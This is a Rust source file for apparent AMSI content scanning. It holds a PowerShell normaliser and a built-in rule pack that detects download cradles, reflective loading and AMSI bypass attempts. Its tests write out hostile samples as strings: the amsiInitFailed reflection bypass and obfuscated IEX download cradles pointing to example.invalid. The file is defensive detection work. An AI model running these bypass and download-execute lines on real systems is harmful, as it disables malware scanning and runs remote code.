//! AMSI dynamic-code content rules, `.NET` reflection controls, and bounded
//! non-executing PowerShell content normalisation (#96).

#![forbid(unsafe_code)]

use regex_automata::meta::Builder as RegexBuilder;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::context::cmdline::{decode_base64_utf8, decode_base64_utf16le};

/// Current version of the built-in dynamic-code AMSI content pack (#96).
pub const BUILTIN_AMSI_PACK_VERSION: &str = "1.0.0";
/// Maximum input buffer normalised by [`normalize_powershell_content`] (256 KiB).
pub const MAX_NORMALIZE_BYTES: usize = 256 * 1024;
/// Maximum compiled regex DFA size for AMSI content rules (256 KiB).
const MAX_REGEX_DFA_BYTES: usize = 256 * 1024;

/// AMSI `appName` scope targeted by a [`ContentRule`] (#96).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum AmsiAppScope {
    /// Any AMSI-enlightened host.
    #[default]
    Any,
    /// PowerShell (`PowerShell_*`).
    PowerShell,
    /// Windows Script Host (`VBScript`, `JScript`).
    Wsh,
    /// Office VBA / Excel 4.0 XLM (`Office_VBA`, `Excel4`).
    Vba,
    /// `.NET` Common Language Runtime (`DotNet`).
    DotNet,
    /// Windows Management Instrumentation (`WMI`).
    Wmi,
}

impl AmsiAppScope {
    /// Returns whether an observed AMSI `appName` belongs to this scope.
    #[must_use]
    pub fn matches_app_name(self, app_name: &str) -> bool {
        let lower = app_name.to_ascii_lowercase();
        match self {
            Self::Any => true,
            Self::PowerShell => lower.starts_with("powershell") || lower.contains("pwsh"),
            Self::Wsh => {
                lower.contains("vbscript")
                    || lower.contains("jscript")
                    || lower.contains("wscript")
                    || lower.contains("cscript")
            }
            Self::Vba => {
                lower.contains("vba") || lower.contains("excel") || lower.contains("office")
            }
            Self::DotNet => lower.contains("dotnet") || lower.contains(".net"),
            Self::Wmi => lower == "wmi" || lower.starts_with("wmi_"),
        }
    }
}

/// Matching mode for a [`ContentRule`] (#96).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]
pub enum ContentRuleMatch {
    /// Exact SHA-256 hex digest of the normalised content buffer.
    Sha256 {
        /// Lowercase 64-character SHA-256 hex digest.
        digest: String,
    },
    /// Case-insensitive substring match against the normalised content buffer.
    Literal {
        /// Substring to look for.
        needle: String,
    },
    /// Bounded linear-time regular expression against the normalised content buffer.
    Regex {
        /// Rust regex pattern (no look-around or backreferences).
        pattern: String,
    },
    /// Ordered sequence of case-insensitive tokens that must all appear in order.
    TokenSequence {
        /// Ordered tokens that must appear in sequence.
        #[schemars(length(min = 1, max = 16))]
        tokens: Vec<String>,
    },
}

/// Action taken when a [`ContentRule`] matches (#96).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum ContentRuleAction {
    /// Return `AMSI_RESULT_DETECTED` to abort execution.
    #[default]
    Block,
    /// Emit an audit event and return `AMSI_RESULT_NOT_DETECTED`.
    Audit,
    /// Explicitly allow matching content (never overrides a `Block` rule).
    Allow,
}

/// Declarative AMSI content rule (#96).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ContentRule {
    /// Stable rule slug.
    pub id: String,
    /// Human-readable title.
    pub name: String,
    /// AMSI host scope.
    #[serde(default)]
    pub scope: AmsiAppScope,
    /// Matcher applied to normalised content.
    pub matcher: ContentRuleMatch,
    /// Action taken on match.
    #[serde(default)]
    pub action: ContentRuleAction,
    /// MITRE ATT&CK technique tags (e.g. `T1059.001`, `T1562.001`).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub mitre_tags: Vec<String>,
    /// Whether this rule is active.
    #[serde(default = "default_true")]
    pub enabled: bool,
}

const fn default_true() -> bool {
    true
}

/// Versioned collection of AMSI content rules (#96).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct AmsiContentPack {
    /// Pack identifier.
    pub id: String,
    /// Semantic version string.
    pub version: String,
    /// Rules in the pack.
    pub rules: Vec<ContentRule>,
}

/// `.NET` in-memory reflection loading controls (`scripts.amsi.dotnet_reflection`, #96).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(default, deny_unknown_fields)]
pub struct DotNetReflectionSettings {
    /// Block unsigned in-memory `Assembly.Load(byte[])` / `Assembly.LoadFrom` via AMSI.
    pub block_in_memory_assembly_load: bool,
    /// Host process names exempted from in-memory `.NET` assembly blocking (e.g. build tools).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub host_exceptions: Vec<String>,
}

/// Result of evaluating an AMSI buffer against a [`ContentRule`] list.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ContentEvaluation {
    /// Effective action (`Block` > `Audit` > `Allow`; `None` if no rule matched).
    pub action: Option<ContentRuleAction>,
    /// IDs of every matching rule.
    pub matched_rule_ids: Vec<String>,
    /// IDs of the matching rules whose action is `block`, taken from the
    /// rules that actually matched (a disabled rule sharing an ID never counts).
    pub block_rule_ids: Vec<String>,
    /// SHA-256 hex digest of the normalised buffer.
    pub normalised_sha256: String,
    /// Whether the buffer exceeded the normaliser's byte limit, so its tail
    /// was not scanned.
    pub truncated: bool,
}

/// Bounded, non-executing PowerShell content normaliser (#96).
///
/// Performs:
/// 1. Truncation to [`MAX_NORMALIZE_BYTES`] for DoS safety.
/// 2. Backtick escape removal outside single-quoted literals (preserving `` `n ``, `` `r ``, `` `t ``).
/// 3. Simple adjacent string concatenation folding (`'a'+'b'`, `"a"+"b"`).
/// 4. Best-effort decoding of embedded `-EncodedCommand` / `FromBase64String('...')` base64 blobs
///    appended as commentary so downstream matchers see decoded payloads.
/// 5. Lowercasing and ASCII whitespace collapsing.
#[must_use]
pub fn normalize_powershell_content(raw: &str) -> String {
    let bounded = truncate_utf8(raw, MAX_NORMALIZE_BYTES);
    let de_ticked = strip_powershell_backticks(bounded);
    let joined = fold_string_concat(&de_ticked);
    let mut normalized = collapse_and_lower(&joined);

    // Best-effort non-executing decode of FromBase64String('...') blobs.
    let mut decoded_fragments = Vec::new();
    let lower = joined.to_ascii_lowercase();
    let marker = "frombase64string(";
    let mut search_from = 0usize;
    let mut count = 0usize;
    while count < 4 {
        let Some(rel) = lower[search_from..].find(marker) else {
            break;
        };
        let start = search_from + rel + marker.len();
        let rest = &joined[start..];
        let trimmed = rest.trim_start();
        if let Some(quote) = trimmed.chars().next().filter(|c| *c == '\'' || *c == '"') {
            let inner = &trimmed[1..];
            if let Some(end) = inner.find(quote) {
                let candidate = &inner[..end];
                if let Some(decoded) =
                    decode_base64_utf8(candidate).or_else(|| decode_base64_utf16le(candidate))
                {
                    decoded_fragments.push(collapse_and_lower(&decoded));
                }
            }
        }
        search_from = start;
        count += 1;
    }

    for frag in decoded_fragments {
        if !frag.is_empty() {
            normalized.push(' ');
            normalized.push_str(&frag);
        }
    }

    normalized
}

/// Computes the lowercase hex SHA-256 digest of a UTF-8 string.
#[must_use]
pub fn sha256_hex(content: &str) -> String {
    let digest = Sha256::digest(content.as_bytes());
    let mut out = String::with_capacity(64);
    for b in digest {
        use core::fmt::Write;
        let _ = write!(&mut out, "{b:02x}");
    }
    out
}

/// Evaluates an AMSI buffer for `app_name` against `rules`.
///
/// Block rules always take precedence over audit and allow rules.
#[must_use]
pub fn evaluate_content_rules(
    app_name: &str,
    content: &str,
    rules: &[ContentRule],
) -> ContentEvaluation {
    let normalized = normalize_powershell_content(content);
    let digest = sha256_hex(&normalized);
    let mut matched = Vec::new();
    let mut block_rule_ids = Vec::new();
    let mut has_block = false;
    let mut has_audit = false;
    let mut has_allow = false;

    for rule in rules {
        if !rule.enabled || !rule.scope.matches_app_name(app_name) {
            continue;
        }
        if matcher_matches(&rule.matcher, &normalized, &digest) {
            matched.push(rule.id.clone());
            match rule.action {
                ContentRuleAction::Block => {
                    has_block = true;
                    block_rule_ids.push(rule.id.clone());
                }
                ContentRuleAction::Audit => has_audit = true,
                ContentRuleAction::Allow => has_allow = true,
            }
        }
    }

    let action = if has_block {
        Some(ContentRuleAction::Block)
    } else if has_audit {
        Some(ContentRuleAction::Audit)
    } else if has_allow {
        Some(ContentRuleAction::Allow)
    } else {
        None
    };

    ContentEvaluation {
        action,
        matched_rule_ids: matched,
        block_rule_ids,
        normalised_sha256: digest,
        truncated: content.len() > MAX_NORMALIZE_BYTES,
    }
}

/// Returns the built-in dynamic-code & AMSI tamper-indicator content pack (#96).
#[must_use]
pub fn builtin_dynamic_code_pack() -> AmsiContentPack {
    AmsiContentPack {
        id: "palisade.builtin.amsi_dynamic_code".to_owned(),
        version: BUILTIN_AMSI_PACK_VERSION.to_owned(),
        rules: vec![
            ContentRule {
                id: "amsi.ps.download_cradle_iex".to_owned(),
                name: "PowerShell web download cradle piped to Invoke-Expression".to_owned(),
                scope: AmsiAppScope::PowerShell,
                matcher: ContentRuleMatch::Regex {
                    pattern: r"(downloadstring|downloaddata|invoke-webrequest|iwr|irm|invoke-restmethod|webclient).{0,160}(invoke-expression|\biex\b)".to_owned(),
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1059.001".to_owned(), "T1105".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.ps.iex_download_cradle".to_owned(),
                name: "Invoke-Expression wrapping web download cradle".to_owned(),
                scope: AmsiAppScope::PowerShell,
                matcher: ContentRuleMatch::Regex {
                    pattern: r"(invoke-expression|\biex\b).{0,80}(downloadstring|downloaddata|invoke-webrequest|iwr|irm|invoke-restmethod|webclient)".to_owned(),
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1059.001".to_owned(), "T1105".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.ps.reflection_assembly_load".to_owned(),
                name: "PowerShell reflective .NET assembly load".to_owned(),
                scope: AmsiAppScope::PowerShell,
                matcher: ContentRuleMatch::TokenSequence {
                    tokens: vec!["reflection.assembly".to_owned(), "load".to_owned()],
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1620".to_owned(), "T1059.001".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.ps.add_type_pinvoke".to_owned(),
                name: "PowerShell Add-Type with unmanaged P/Invoke or memory allocation".to_owned(),
                scope: AmsiAppScope::PowerShell,
                matcher: ContentRuleMatch::Regex {
                    pattern: r"add-type.{0,200}(dllimport|virtualalloc|createthread|rtlmovememory)".to_owned(),
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1055".to_owned(), "T1059.001".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.ps.marshal_virtualalloc".to_owned(),
                name: "PowerShell Marshal memory copy combined with VirtualAlloc".to_owned(),
                scope: AmsiAppScope::PowerShell,
                matcher: ContentRuleMatch::TokenSequence {
                    tokens: vec!["virtualalloc".to_owned(), "marshal".to_owned()],
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1055".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.bypass.amsi_init_failed".to_owned(),
                name: "AMSI bypass indicator (amsiInitFailed reflection tamper)".to_owned(),
                scope: AmsiAppScope::Any,
                matcher: ContentRuleMatch::Literal {
                    needle: "amsiinitfailed".to_owned(),
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1562.001".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.bypass.amsi_scan_buffer".to_owned(),
                name: "AMSI bypass indicator (AmsiScanBuffer memory patch)".to_owned(),
                scope: AmsiAppScope::Any,
                matcher: ContentRuleMatch::Literal {
                    needle: "amsiscanbuffer".to_owned(),
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1562.001".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.bypass.amsi_utils".to_owned(),
                name: "AMSI bypass indicator (AmsiUtils reflection lookup)".to_owned(),
                scope: AmsiAppScope::Any,
                matcher: ContentRuleMatch::Literal {
                    needle: "amsiutils".to_owned(),
                },
                action: ContentRuleAction::Block,
                mitre_tags: vec!["T1562.001".to_owned()],
                enabled: true,
            },
            ContentRule {
                id: "amsi.ps.add_type_audit".to_owned(),
                name: "PowerShell Add-Type dynamic compilation audit".to_owned(),
                scope: AmsiAppScope::PowerShell,
                matcher: ContentRuleMatch::Literal {
                    needle: "add-type".to_owned(),
                },
                action: ContentRuleAction::Audit,
                mitre_tags: vec!["T1027.004".to_owned()],
                enabled: true,
            },
        ],
    }
}

pub(crate) fn matcher_matches(matcher: &ContentRuleMatch, normalized: &str, digest: &str) -> bool {
    match matcher {
        ContentRuleMatch::Sha256 { digest: expected } => {
            digest.eq_ignore_ascii_case(expected.trim())
        }
        ContentRuleMatch::Literal { needle } => {
            let needle_lower = needle.to_ascii_lowercase();
            !needle_lower.is_empty() && normalized.contains(&needle_lower)
        }
        ContentRuleMatch::Regex { pattern } => {
            let mut cfg = regex_automata::meta::Config::new();
            cfg = cfg.dfa_size_limit(Some(MAX_REGEX_DFA_BYTES));
            RegexBuilder::new()
                .configure(cfg)
                .build(pattern)
                .is_ok_and(|re| re.is_match(normalized))
        }
        ContentRuleMatch::TokenSequence { tokens } => {
            if tokens.is_empty() {
                return false;
            }
            let mut cursor = 0usize;
            for tok in tokens {
                let tok_lower = tok.to_ascii_lowercase();
                if tok_lower.is_empty() {
                    return false;
                }
                let Some(rel) = normalized[cursor..].find(&tok_lower) else {
                    return false;
                };
                cursor += rel + tok_lower.len();
            }
            true
        }
    }
}

fn truncate_utf8(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut idx = max_bytes;
    while idx > 0 && !s.is_char_boundary(idx) {
        idx -= 1;
    }
    &s[..idx]
}

fn strip_powershell_backticks(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    let mut in_single_quote = false;
    let mut in_double_quote = false;
    while let Some(c) = chars.next() {
        if c == '\'' && !in_double_quote {
            in_single_quote = !in_single_quote;
            out.push(c);
            continue;
        }
        if c == '"' && !in_single_quote {
            in_double_quote = !in_double_quote;
            out.push(c);
            continue;
        }
        if !in_single_quote && c == '`' {
            match chars.peek().copied() {
                Some('n' | 'r' | 't') if in_double_quote => {
                    chars.next();
                    out.push(' ');
                }
                Some(next) => {
                    chars.next();
                    out.push(next);
                }
                None => {}
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn fold_string_concat(s: &str) -> String {
    // Collapse simple adjacent `'foo' + 'bar'` and `"foo" + "bar"` concatenations
    // used to evade naive string matching (e.g. `'Amsi'+'Utils'`).
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut i = 0usize;
    while i < bytes.len() {
        let ch = s[i..].chars().next().unwrap_or('\0');
        let ch_len = ch.len_utf8();
        if ch == '\'' || ch == '"' {
            // Check if this closing quote is followed by optional whitespace, `+`,
            // optional whitespace, and the same opening quote.
            let mut j = i + 1;
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            if j < bytes.len() && bytes[j] == b'+' {
                j += 1;
                while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                    j += 1;
                }
                if j < bytes.len() && bytes[j] == ch as u8 {
                    i = j + 1;
                    continue;
                }
            }
        }
        out.push(ch);
        i += ch_len;
    }
    out
}

fn collapse_and_lower(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut prev_ws = true;
    for ch in s.chars() {
        if ch.is_whitespace() {
            if !prev_ws {
                out.push(' ');
                prev_ws = true;
            }
        } else {
            for lc in ch.to_lowercase() {
                out.push(lc);
            }
            prev_ws = false;
        }
    }
    if out.ends_with(' ') {
        out.pop();
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn normalizer_strips_backticks_and_folds_string_concat() {
        let obfuscated = r#"[Ref].Assembly.GetType('System.Management.Automation.'+'Amsi'+'Utils').GetField('amsi'+'InitFailed','NonPublic,Static').SetValue($null,$true)"#;
        let norm = normalize_powershell_content(obfuscated);
        assert!(norm.contains("amsiutils"), "got: {norm}");
        assert!(norm.contains("amsiinitfailed"), "got: {norm}");

        let backticked = "I`nv`oke-Ex`pr`ession (New-Object Net.WebClient).Do`wn`loadString('https://example.invalid/a.ps1')";
        let norm2 = normalize_powershell_content(backticked);
        assert!(norm2.contains("invoke-expression"), "got: {norm2}");
        assert!(norm2.contains("downloadstring"), "got: {norm2}");
    }

    #[test]
    fn builtin_pack_blocks_download_cradles_and_amsi_bypass() {
        let pack = builtin_dynamic_code_pack();

        let eval = evaluate_content_rules(
            "PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "I`EX (i`wr https://example.invalid/p.ps1 -UseBasicParsing)",
            &pack.rules,
        );
        assert_eq!(eval.action, Some(ContentRuleAction::Block));
        assert!(eval.matched_rule_ids.iter().any(|id| id.contains("cradle")));

        let bypass = evaluate_content_rules(
            "PowerShell_7",
            "[Ref].Assembly.GetType('System.Management.Automation.' + 'Amsi' + 'Utils')",
            &pack.rules,
        );
        assert_eq!(bypass.action, Some(ContentRuleAction::Block));
        assert!(
            bypass
                .matched_rule_ids
                .contains(&"amsi.bypass.amsi_utils".to_owned())
        );

        let benign = evaluate_content_rules("PowerShell_7", "Get-ChildItem C:\\Logs", &pack.rules);
        assert_eq!(benign.action, None);
        assert!(benign.matched_rule_ids.is_empty());
        assert!(benign.block_rule_ids.is_empty());
        assert!(!benign.truncated);
        assert!(
            bypass
                .block_rule_ids
                .contains(&"amsi.bypass.amsi_utils".to_owned())
        );
        let long = "a".repeat(MAX_NORMALIZE_BYTES + 1);
        assert!(evaluate_content_rules("PowerShell_7", &long, &pack.rules).truncated);
    }

    #[test]
    fn normalizer_decodes_embedded_frombase64string_payload() {
        let pack = builtin_dynamic_code_pack();
        // UTF-8 base64 of "AmsiScanBuffer" -> "QW1zaVNjYW5CdWZmZXI="
        let script =
            "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('QW1zaVNjYW5CdWZmZXI='))";
        let eval = evaluate_content_rules("PowerShell_7", script, &pack.rules);
        assert_eq!(eval.action, Some(ContentRuleAction::Block));
        assert!(
            eval.matched_rule_ids
                .contains(&"amsi.bypass.amsi_scan_buffer".to_owned())
        );
    }

    #[test]
    fn sha256_matcher_matches_normalised_digest() {
        let norm = normalize_powershell_content("Write-Host   'Hello'");
        let digest = sha256_hex(&norm);
        let rules = vec![ContentRule {
            id: "test.hash".to_owned(),
            name: "Hash match".to_owned(),
            scope: AmsiAppScope::PowerShell,
            matcher: ContentRuleMatch::Sha256 { digest },
            action: ContentRuleAction::Block,
            mitre_tags: Vec::new(),
            enabled: true,
        }];
        let eval = evaluate_content_rules("PowerShell_7", "write-host 'Hello'", &rules);
        assert_eq!(eval.action, Some(ContentRuleAction::Block));
    }
}
